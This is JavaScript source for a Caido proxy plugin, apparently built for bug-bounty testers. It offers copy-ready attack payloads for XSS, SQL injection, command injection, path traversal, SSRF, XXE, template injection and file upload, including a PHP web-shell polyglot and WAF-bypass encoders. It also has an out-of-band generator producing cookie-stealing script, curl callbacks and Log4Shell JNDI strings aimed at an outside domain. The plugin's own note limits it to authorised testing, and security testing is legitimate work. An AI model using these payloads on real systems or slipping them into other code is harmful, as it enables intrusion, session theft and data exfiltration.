/*
 * BugHunter Toolkit — Caido frontend plugin
 * ------------------------------------------
 * Adds a "BugHunter" page to the Caido sidebar with three tabs:
 *   1. Payloads     — curated, copy-ready payloads grouped by vuln class
 *   2. Methodology  — an OWASP-Top-10 testing checklist you can tick off
 *   3. HTTPQL       — a cheat-sheet of HTTPQL filters for the proxy history
 *
 * This plugin is 100% self-contained (no backend, no network) so it works
 * offline inside Caido. The FULL payload library + vuln explainers live in
 * the repo (/payloads, /vulnerabilities) and the companion website.
 *
 * Caido loads this file as an ES module and calls the exported init(sdk).
 * Docs: https://developer.caido.io/plugins/reference/sdks/frontend/
 *
 * To edit: each payload group is just an object in PAYLOADS below — add a
 * category or a line and reinstall. Styles are injected by injectStyles().
 */

// ---------------------------------------------------------------------------
// DATA: curated payloads. Lines starting with "# " render as dim comments.
// Kept deliberately compact; the repo holds the exhaustive lists.
// ---------------------------------------------------------------------------
const PAYLOADS = {
  "XSS (Cross-Site Scripting)": [
    "# Basic reflection probes",
    "<script>alert(document.domain)</script>",
    "\"><script>alert(document.domain)</script>",
    "'><img src=x onerror=alert(document.domain)>",
    "<svg/onload=alert(document.domain)>",
    "# Attribute / event-handler breakouts",
    "\" autofocus onfocus=alert(document.domain) x=\"",
    "javascript:alert(document.domain)",
    "# Polyglot (fires in many contexts at once)",
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
    "# DOM-sink test values",
    "#<img src=x onerror=alert(1)>",
    "?q=<img src=x onerror=alert(1)>"
  ],
  "SQL Injection": [
    "# Auth-bypass (login forms)",
    "' OR '1'='1'-- -",
    "admin'-- -",
    "\" OR \"\"=\"",
    "# Error-based detection",
    "'",
    "')",
    "' AND 1=CONVERT(int,@@version)-- -",
    "# UNION (adjust column count)",
    "' UNION SELECT NULL-- -",
    "' UNION SELECT NULL,NULL,NULL-- -",
    "# Boolean / time-based blind",
    "' AND 1=1-- -",
    "' AND 1=2-- -",
    "'; WAITFOR DELAY '0:0:5'-- -",
    "' AND SLEEP(5)-- -"
  ],
  "Command Injection": [
    "# Separators — append to a param you control",
    "; id",
    "| id",
    "|| id",
    "& whoami",
    "`id`",
    "$(id)",
    "# Time-based (blind) — confirm with a delay",
    "; sleep 5",
    "| ping -c 5 127.0.0.1",
    "$(sleep 5)"
  ],
  "Path Traversal / LFI": [
    "../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "/etc/passwd%00",
    "..\\..\\..\\windows\\win.ini",
    "php://filter/convert.base64-encode/resource=index.php"
  ],
  "SSRF (Server-Side Request Forgery)": [
    "http://127.0.0.1/",
    "http://localhost:80/",
    "# Cloud metadata endpoints",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "# Bypasses",
    "http://127.1/",
    "http://0x7f000001/",
    "http://[::1]/",
    "http://localhost#@evil.com/"
  ],
  "SSTI (Template Injection)": [
    "# Detection — a reflected '49' means {{7*7}} evaluated",
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
    "#{7*7}",
    "# Engine fingerprint / RCE probes",
    "{{7*'7'}}",
    "${{7*7}}",
    "{{config}}",
    "{{''.__class__.__mro__[1].__subclasses__()}}"
  ],
  "XXE (XML External Entity)": [
    "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
    "<!DOCTYPE r [<!ENTITY x SYSTEM \"http://COLLAB/xxe\">]>",
    "<!DOCTYPE r [<!ENTITY % p SYSTEM \"http://COLLAB/evil.dtd\">%p;]>"
  ],
  "Open Redirect": [
    "//evil.com",
    "https://evil.com",
    "/\\evil.com",
    "https:evil.com",
    "//evil.com/%2f..",
    "https://trusted.com@evil.com"
  ],
  "NoSQL Injection": [
    "# JSON body operators",
    "{\"$gt\": \"\"}",
    "{\"$ne\": null}",
    "{\"username\": {\"$ne\": null}, \"password\": {\"$ne\": null}}",
    "# Query-string style",
    "username[$ne]=1&password[$ne]=1"
  ],
  "CRLF / Header Injection": [
    "%0d%0aSet-Cookie:injected=1",
    "%0d%0aLocation:https://evil.com",
    "%E5%98%8D%E5%98%8ASet-Cookie:injected=1"
  ],
  "GraphQL": [
    "# Introspection — dump the whole schema",
    "{\"query\":\"{__schema{types{name,fields{name}}}}\"}",
    "# Alias batching — brute force / rate-limit bypass",
    "{\"query\":\"{a:user(id:1){name} b:user(id:2){name}}\"}",
    "# IDOR via object id",
    "{\"query\":\"{user(id:2){email,passwordHash}}\"}",
    "# Injection inside an argument",
    "{\"query\":\"{user(id:\\\"1 OR 1=1\\\"){name}}\"}"
  ],
  "Prototype Pollution": [
    "# Query-string (client-side)",
    "?__proto__[isAdmin]=true",
    "?constructor[prototype][isAdmin]=true",
    "# JSON body (server-side merge sinks)",
    "{\"__proto__\":{\"isAdmin\":true}}",
    "{\"constructor\":{\"prototype\":{\"isAdmin\":true}}}"
  ],
  "File Upload": [
    "# Extension / filter bypasses",
    "shell.php.jpg",
    "shell.pHp",
    "shell.php%00.jpg",
    "shell.phtml",
    "# GIF-prefixed PHP polyglot",
    "GIF89a;<?php system($_GET['c']); ?>",
    "# SVG stored XSS",
    "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=alert(document.domain)/>"
  ],
  "Mass Assignment": [
    "# Add these fields to JSON/form bodies",
    "\"role\":\"admin\"",
    "\"isAdmin\":true",
    "\"verified\":true",
    "\"balance\":999999",
    "\"user_id\":1"
  ],
  "Header Attacks": [
    "# Host-header injection (reset poisoning, routing)",
    "Host: evil.com",
    "X-Forwarded-Host: evil.com",
    "# Spoof source IP / reach internal",
    "X-Forwarded-For: 127.0.0.1",
    "X-Original-URL: /admin",
    "# Method override",
    "X-HTTP-Method-Override: PUT"
  ]
};

// ---------------------------------------------------------------------------
// DATA: methodology checklist. One array per phase; each item is a step.
// ---------------------------------------------------------------------------
const METHODOLOGY = {
  "Recon & Mapping": [
    "Define scope & save it in Caido Scope (never test out-of-scope)",
    "Spider the app; browse every feature with the proxy on",
    "Enumerate subdomains, endpoints, JS files, hidden params",
    "Note the tech stack (headers, cookies, error pages, favicons)"
  ],
  "A01 Broken Access Control": [
    "Swap IDs / UUIDs to reach other users' objects (IDOR)",
    "Replay privileged requests as a low-priv / no-auth user",
    "Force-browse admin paths; try method override (GET→PUT/DELETE)",
    "Tamper with role/flag params in body, cookies, JWT claims"
  ],
  "A02 Cryptographic Failures": [
    "Check TLS, HSTS, and that secrets aren't sent in URLs",
    "Look for sensitive data in responses / storage / JWTs",
    "Test JWT: alg=none, weak secret, key confusion (RS→HS)"
  ],
  "A03 Injection": [
    "Fuzz every param for SQLi (error, boolean, time)",
    "Test command injection on anything that touches the OS",
    "Test SSTI where input is reflected into a template",
    "Test XSS in every sink: HTML, attribute, JS, URL, DOM"
  ],
  "A04 / A05 Design & Misconfig": [
    "Test business logic: price/quantity/step-skipping abuse",
    "Check security headers, directory listing, default creds",
    "Hunt exposed files: .git, .env, backups, swagger, actuator"
  ],
  "A07 Auth Failures": [
    "Test password reset, MFA bypass, session fixation",
    "Check rate-limiting on login / OTP / reset",
    "Test for username enumeration and weak lockout"
  ],
  "A10 SSRF & Server-Side": [
    "Test every URL/fetch param against localhost & 169.254.169.254",
    "Use an OOB collaborator for blind SSRF / XXE / RCE",
    "Check for open redirects that chain into SSRF/OAuth theft"
  ]
};

// ---------------------------------------------------------------------------
// DATA: HTTPQL cheat-sheet. Each row = [query, what it finds].
// ---------------------------------------------------------------------------
const HTTPQL = [
  ["resp.code.gte:500", "Server errors — often where bugs hide"],
  ["req.method.eq:\"POST\"", "All POST requests (state-changing)"],
  ["req.ext.eq:\".js\"", "JavaScript files (find DOM sinks, endpoints)"],
  ["resp.raw.cont:\"SQL syntax\"", "Reflected SQL error signatures"],
  ["resp.raw.cont:\"stack trace\"", "Leaked stack traces / debug output"],
  ["req.query.cont:\"redirect\"", "Params that smell like open-redirects"],
  ["req.raw.cont:\"Authorization\"", "Requests carrying auth tokens"],
  ["resp.raw.regex:\"AKIA[0-9A-Z]{16}\"", "Possible AWS access keys in responses"],
  ["req.host.cont:\"api\"", "API traffic"],
  ["preset:\"In Scope\"", "Limit to your defined scope"]
];

// ---------------------------------------------------------------------------
// STYLES: injected once so the plugin needs no manifest style entry.
// ---------------------------------------------------------------------------
function injectStyles() {
  if (document.getElementById("bughunter-styles")) return;
  const el = document.createElement("style");
  el.id = "bughunter-styles";
  el.textContent = `
    .bh-wrap{padding:16px;max-width:1100px;margin:0 auto;font-size:13px;}
    .bh-tabs{display:flex;gap:8px;margin-bottom:16px;border-bottom:1px solid var(--c-border,#2a2a35);}
    .bh-tab{padding:8px 14px;cursor:pointer;border:none;background:none;color:var(--c-fg-subtle,#9aa);border-bottom:2px solid transparent;font-size:13px;}
    .bh-tab.active{color:var(--c-fg,#e8e8ef);border-bottom-color:var(--c-primary,#6ee7b7);font-weight:600;}
    .bh-panel{display:none;} .bh-panel.active{display:block;}
    .bh-group{margin-bottom:18px;border:1px solid var(--c-border,#2a2a35);border-radius:8px;overflow:hidden;}
    .bh-ghead{display:flex;justify-content:space-between;align-items:center;padding:8px 12px;background:var(--c-bg-subtle,#1b1b22);font-weight:600;}
    .bh-copy{cursor:pointer;border:1px solid var(--c-border,#2a2a35);background:none;color:var(--c-fg-subtle,#9aa);border-radius:5px;padding:3px 9px;font-size:12px;}
    .bh-copy:hover{color:var(--c-fg,#e8e8ef);}
    .bh-lines{margin:0;padding:10px 12px;white-space:pre-wrap;word-break:break-all;font-family:ui-monospace,Menlo,monospace;line-height:1.5;}
    .bh-c{color:var(--c-fg-subtle,#6b7280);} /* comment line */
    .bh-check{display:flex;gap:8px;align-items:flex-start;padding:5px 0;}
    .bh-check input{margin-top:2px;}
    .bh-h{margin:14px 0 6px;color:var(--c-primary,#6ee7b7);font-size:13px;}
    table.bh-q{width:100%;border-collapse:collapse;}
    table.bh-q td{border-bottom:1px solid var(--c-border,#2a2a35);padding:7px 8px;vertical-align:top;}
    table.bh-q td:first-child{font-family:ui-monospace,Menlo,monospace;color:var(--c-primary,#6ee7b7);white-space:nowrap;}
    .bh-note{color:var(--c-fg-subtle,#9aa);margin-bottom:14px;}
    .bh-row{display:flex;gap:16px;align-items:center;flex-wrap:wrap;margin-bottom:12px;}
    .bh-row label{color:var(--c-fg-subtle,#9aa);font-size:12px;}
    .bh-row select,.bh-row input{background:var(--c-bg-subtle,#1b1b22);color:var(--c-fg,#e8e8ef);border:1px solid var(--c-border,#2a2a35);border-radius:5px;padding:4px 8px;font-size:13px;}
    .bh-chk{margin-right:10px;color:var(--c-fg-subtle,#9aa);}
    .bh-pl{display:flex;justify-content:space-between;align-items:center;gap:10px;padding:6px 10px;border:1px solid var(--c-border,#2a2a35);border-radius:6px;margin-bottom:6px;}
    .bh-pl code{word-break:break-all;font-family:ui-monospace,Menlo,monospace;}
  `;
  document.head.appendChild(el);
}

// Small helper: copy text to clipboard with a brief button flash.
function copyText(text, btn) {
  navigator.clipboard.writeText(text).then(() => {
    const old = btn.textContent;
    btn.textContent = "Copied!";
    setTimeout(() => (btn.textContent = old), 1200);
  });
}

// Escape user-facing strings before inserting as text (defensive).
function esc(s) {
  return String(s).replace(/[&<>"]/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
}

// Build the Payloads tab.
function buildPayloads() {
  const panel = document.createElement("div");
  panel.className = "bh-panel active";
  const note = document.createElement("p");
  note.className = "bh-note";
  note.textContent = "Copy-ready probes. Only test targets you are authorised to test. Full lists live in /payloads and the website.";
  panel.appendChild(note);

  for (const [cat, lines] of Object.entries(PAYLOADS)) {
    const group = document.createElement("div");
    group.className = "bh-group";
    // header with a "copy all non-comment lines" button
    const head = document.createElement("div");
    head.className = "bh-ghead";
    const title = document.createElement("span");
    title.textContent = cat;
    const copyBtn = document.createElement("button");
    copyBtn.className = "bh-copy";
    copyBtn.textContent = "Copy all";
    const payloadsOnly = lines.filter((l) => !l.startsWith("# ")).join("\n");
    copyBtn.addEventListener("click", () => copyText(payloadsOnly, copyBtn));
    head.appendChild(title);
    head.appendChild(copyBtn);
    group.appendChild(head);
    // body: render each line, dimming comments
    const body = document.createElement("div");
    body.className = "bh-lines";
    body.innerHTML = lines
      .map((l) => (l.startsWith("# ")
        ? `<span class="bh-c">${esc(l.slice(2))}</span>`
        : esc(l)))
      .join("\n");
    group.appendChild(body);
    panel.appendChild(group);
  }
  return panel;
}

// Build the Methodology tab (checkboxes persist for the session via memory).
function buildMethodology() {
  const panel = document.createElement("div");
  panel.className = "bh-panel";
  const note = document.createElement("p");
  note.className = "bh-note";
  note.textContent = "A quick OWASP-oriented pass. Tick items as you clear them. Deep write-ups per class are in /vulnerabilities.";
  panel.appendChild(note);

  for (const [phase, steps] of Object.entries(METHODOLOGY)) {
    const h = document.createElement("div");
    h.className = "bh-h";
    h.textContent = phase;
    panel.appendChild(h);
    for (const step of steps) {
      const row = document.createElement("label");
      row.className = "bh-check";
      const cb = document.createElement("input");
      cb.type = "checkbox";
      const span = document.createElement("span");
      span.textContent = step;
      row.appendChild(cb);
      row.appendChild(span);
      panel.appendChild(row);
    }
  }
  return panel;
}

// Build the HTTPQL tab.
function buildHttpql() {
  const panel = document.createElement("div");
  panel.className = "bh-panel";
  const note = document.createElement("p");
  note.className = "bh-note";
  note.textContent = "Paste these into the HTTP History filter bar to surface interesting traffic fast.";
  panel.appendChild(note);

  const table = document.createElement("table");
  table.className = "bh-q";
  for (const [q, desc] of HTTPQL) {
    const tr = document.createElement("tr");
    const tdq = document.createElement("td");
    tdq.textContent = q;
    const tdd = document.createElement("td");
    tdd.textContent = desc;
    tr.appendChild(tdq);
    tr.appendChild(tdd);
    table.appendChild(tr);
  }
  panel.appendChild(table);
  return panel;
}

// ---------------------------------------------------------------------------
// ---------------------------------------------------------------------------
// INTERACTIVE TAB — Payload Engine (context-aware + encoder chains, in-app).
// This is the browser port of tools/payload-engine/payloadgen.py so you can
// generate tailored payloads without leaving Caido. Pick a class + context,
// optionally layer encoders to beat a WAF, then copy.
// ---------------------------------------------------------------------------
const ENGINE = {
  xss: {
    html: ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>'],
    attribute: ['"><script>alert(1)</script>', '" autofocus onfocus=alert(1) x="', "' onmouseover=alert(1) '"],
    js: ["';alert(1)//", '";alert(1)//', '</script><script>alert(1)</script>', "'-alert(1)-'"],
    url: ['javascript:alert(1)', 'data:text/html,<script>alert(1)</script>'],
    waf: ['<svG oNloAd=alert`1`>', '<img src=x onerror="&#97;lert(1)">', '<math><mtext></mtext><script>alert(1)</script></math>'],
  },
  sqli: {
    string: ["'", "' OR '1'='1'-- -", '" OR "1"="1'],
    numeric: ['1 OR 1=1', '0 UNION SELECT NULL-- -'],
    blind: ["' OR SLEEP(5)-- -", "'; WAITFOR DELAY '0:0:5'-- -", "' OR pg_sleep(5)-- -"],
  },
  ssti: { detect: ['${7*7}', '{{7*7}}', '<%= 7*7 %>', '#{7*7}'], exploit: ["{{7*'7'}}", '{{config.items()}}'] },
  lfi: { unix: ['../../../../etc/passwd', 'php://filter/convert.base64-encode/resource=index'], win: ['..\\..\\..\\windows\\win.ini'] },
  ssrf: { basic: ['http://127.0.0.1/', 'http://localhost/'], cloud: ['http://169.254.169.254/latest/meta-data/'], bypass: ['http://127.1/', 'http://2130706433/', 'http://[::1]/'] },
  redirect: { url: ['//evil.com', '/\\evil.com', 'https://target.com@evil.com'] },
  cmdi: { unix: ['; id', '| id', '`id`', '$(id)'], win: ['& whoami', '| whoami'] },
};
const ENC = {
  url: (s) => encodeURIComponent(s),
  urldouble: (s) => encodeURIComponent(encodeURIComponent(s)),
  base64: (s) => btoa(unescape(encodeURIComponent(s))),
  html: (s) => s.replace(/[&<>"'/]/g, (c) => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;','/':'&#47;'}[c])),
  unicode: (s) => [...s].map((c) => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0')).join(''),
  mixcase: (s) => [...s].map((c, i) => (i % 2 ? c.toUpperCase() : c.toLowerCase())).join(''),
};
function buildPayloadEngine() {
  const p = document.createElement("div"); p.className = "bh-panel";
  const classes = Object.keys(ENGINE);
  p.innerHTML =
    `<p class="bh-note">Context-aware payloads with chainable WAF-bypass encoders. Same engine as <code>tools/payload-engine</code>.</p>
     <div class="bh-row">
       <label>Class <select id="bh-eng-class">${classes.map((c)=>`<option>${c}</option>`).join("")}</select></label>
       <label>Context <select id="bh-eng-ctx"></select></label>
     </div>
     <div class="bh-row" id="bh-eng-enc"></div>
     <div id="bh-eng-out"></div>`;
  const encoders = Object.keys(ENC);
  p.querySelector("#bh-eng-enc").innerHTML = "Encoders: " +
    encoders.map((e)=>`<label class="bh-chk"><input type="checkbox" value="${e}"> ${e}</label>`).join("");
  const classSel = p.querySelector("#bh-eng-class"), ctxSel = p.querySelector("#bh-eng-ctx"), out = p.querySelector("#bh-eng-out");
  function fillCtx() { ctxSel.innerHTML = Object.keys(ENGINE[classSel.value]).map((c)=>`<option>${c}</option>`).join(""); }
  function render() {
    const chain = [...p.querySelectorAll("#bh-eng-enc input:checked")].map((i)=>i.value);
    let items = ENGINE[classSel.value][ctxSel.value] || [];
    chain.forEach((e) => { items = items.map((x) => ENC[e](x)); });
    out.innerHTML = items.map((x)=>`<div class="bh-pl"><code>${esc(x)}</code><button class="bh-copy" data-c="${esc(x)}">copy</button></div>`).join("");
    out.querySelectorAll(".bh-copy").forEach((b)=>b.addEventListener("click",()=>copyText(b.dataset.c,b)));
  }
  classSel.addEventListener("change", () => { fillCtx(); render(); });
  ctxSel.addEventListener("change", render);
  p.querySelector("#bh-eng-enc").addEventListener("change", render);
  fillCtx(); render();
  return p;
}
// ---------------------------------------------------------------------------
// INTERACTIVE TAB — OOB (blind-vuln) payload generator. Paste your interactsh
// domain (from `interactsh-client` / tools/oob/listen.sh) and get blind
// SSRF/XSS/SQLi/RCE/XXE/Log4Shell payloads, each tagged per class.
// ---------------------------------------------------------------------------
function buildOOB() {
  const p = document.createElement("div"); p.className = "bh-panel";
  p.innerHTML =
    `<p class="bh-note">Blind-vuln payloads for an out-of-band listener. Run <code>interactsh-client</code> (free public server), paste the domain it prints, and a callback proves the bug.</p>
     <div class="bh-row"><label>OOB domain <input id="bh-oob-dom" placeholder="c6xxxx.oast.fun" style="width:240px"></label></div>
     <div id="bh-oob-out"></div>`;
  const tmpl = (d) => ({
    "Blind SSRF": [`http://ssrf.${d}/`, `//ssrf.${d}/`],
    "Blind XSS (stored)": [`"><script src=//bxss.${d}></script>`, `<script>new Image().src='//bxss.${d}/?c='+document.cookie</script>`],
    "Blind SQLi (MSSQL DNS)": [`'; exec master..xp_dirtree '\\\\sqli.${d}\\a'-- -`],
    "Blind RCE": [`; curl http://rce.${d}/`, "`ping -c1 rce." + d + "`"],
    "Blind XXE": [`<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://xxe.${d}/">]><r>&x;</r>`],
    "Log4Shell JNDI": [`\${jndi:ldap://log4j.${d}/a}`],
  });
  const dom = p.querySelector("#bh-oob-dom"), out = p.querySelector("#bh-oob-out");
  function render() {
    const d = dom.value.trim(); if (!d) { out.innerHTML = '<p class="bh-note">Enter your OOB domain above.</p>'; return; }
    out.innerHTML = Object.entries(tmpl(d)).map(([k, arr]) =>
      `<h4 class="bh-h">${esc(k)}</h4>` + arr.map((x)=>`<div class="bh-pl"><code>${esc(x)}</code><button class="bh-copy" data-c="${esc(x)}">copy</button></div>`).join("")).join("");
    out.querySelectorAll(".bh-copy").forEach((b)=>b.addEventListener("click",()=>copyText(b.dataset.c,b)));
  }
  dom.addEventListener("input", render); render();
  return p;
}

// ---------------------------------------------------------------------------
// ENTRYPOINT: Caido calls init(sdk) when the plugin loads.
// ---------------------------------------------------------------------------
export function init(sdk) {
  injectStyles();

  // Root element that becomes the page body.
  const root = document.createElement("div");
  root.className = "bh-wrap";

  // Tab bar
  const tabs = document.createElement("div");
  tabs.className = "bh-tabs";
  const panels = {
    Payloads: buildPayloads(),
    "Payload Engine": buildPayloadEngine(),
    OOB: buildOOB(),
    Methodology: buildMethodology(),
    HTTPQL: buildHttpql()
  };
  const tabBtns = {};
  for (const name of Object.keys(panels)) {
    const btn = document.createElement("button");
    btn.className = "bh-tab" + (name === "Payloads" ? " active" : "");
    btn.textContent = name;
    btn.addEventListener("click", () => {
      // toggle active state across tabs + panels
      Object.values(tabBtns).forEach((b) => b.classList.remove("active"));
      Object.values(panels).forEach((p) => p.classList.remove("active"));
      btn.classList.add("active");
      panels[name].classList.add("active");
    });
    tabBtns[name] = btn;
    tabs.appendChild(btn);
  }

  root.appendChild(tabs);
  Object.values(panels).forEach((p) => root.appendChild(p));

  // Register the page and a sidebar entry that routes to it.
  sdk.navigation.addPage("/bughunter", { body: root });
  sdk.sidebar.registerItem("BugHunter", "/bughunter", { icon: "fas fa-bug" });

  // Best-effort: add a right-click command "Open BugHunter" on request rows.
  // Wrapped in try/catch because the command/menu SDK surface can differ
  // between Caido versions — if it's unavailable, the page still works.
  try {
    if (sdk.commands && sdk.commands.register) {
      sdk.commands.register("bughunter.open", {
        name: "Open BugHunter",
        run: () => sdk.navigation.goTo("/bughunter"),
      });
      if (sdk.menu && sdk.menu.registerItem) {
        sdk.menu.registerItem({ type: "RequestRow", commandId: "bughunter.open", leadingIcon: "fas fa-bug" });
      }
    }
  } catch (e) {
    (sdk.console && sdk.console.log ? sdk.console.log : console.log)("BugHunter: menu registration skipped (" + e + ")");
  }
}
